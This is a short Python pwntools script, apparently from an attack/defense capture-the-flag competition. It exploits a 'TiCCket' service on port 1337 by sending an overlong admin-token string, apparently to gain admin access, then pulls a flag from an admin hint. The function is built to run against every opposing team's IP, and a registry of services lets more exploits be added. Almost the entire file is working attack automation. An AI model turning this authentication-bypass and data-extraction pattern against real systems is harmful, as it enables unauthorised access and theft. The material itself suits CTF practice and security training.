from pwn import *

# Riduciamo i log di pwntools per non intasare l'output multithread
context.log_level = 'error'

def exploit_TiCCket(ip: str, team_id: int, flag_id_info: dict) -> list[str]:
    """
    Funzione di exploit per TiCCket.
    Riceve l'IP, l'ID del team e un dizionario contenente le info delle flagId per l'iterazione corrente.
    """
    try:
        # Il sistema centrale ci ha passato il flag_id_info. Se è vuoto, il server
        # non ha generato flagId per questo team (es. macchina giù da tempo)
        if not flag_id_info:
            return []

        ctf_id = flag_id_info.get("ctf_id")
        if not ctf_id:
            return []

        # Attacco vero e proprio
        io = remote(ip, 1337, timeout=3)
        io.sendlineafter(b"> ", b"1")
        io.sendlineafter(b"CTF ID: ", ctf_id.encode())
        io.sendlineafter(b"Admin token (leave empty for player): ", b"aaaaaaaaaaaaaaaaaaaaaaaaaaaa")
        io.sendlineafter(b"> ", b"3")
        io.sendlineafter(b"Index: ", b"0")
        io.sendlineafter(b"> ", b"2")
        io.recvuntil(b"Admin: Here's a hint: ")
        
        flag = io.recvline().decode().strip().split(" ")[-1]
        io.close()

        return [flag]

    except Exception as e:
        # Il blocco try-except è vitale. Se il team ha patchato o la porta è chiusa,
        # fail gracefully restituendo una lista vuota.
        return []

# Mappatura dei servizi. Aggiungi qui i futuri exploit.
EXPLOITS = [
    ("TiCCket", exploit_TiCCket),
]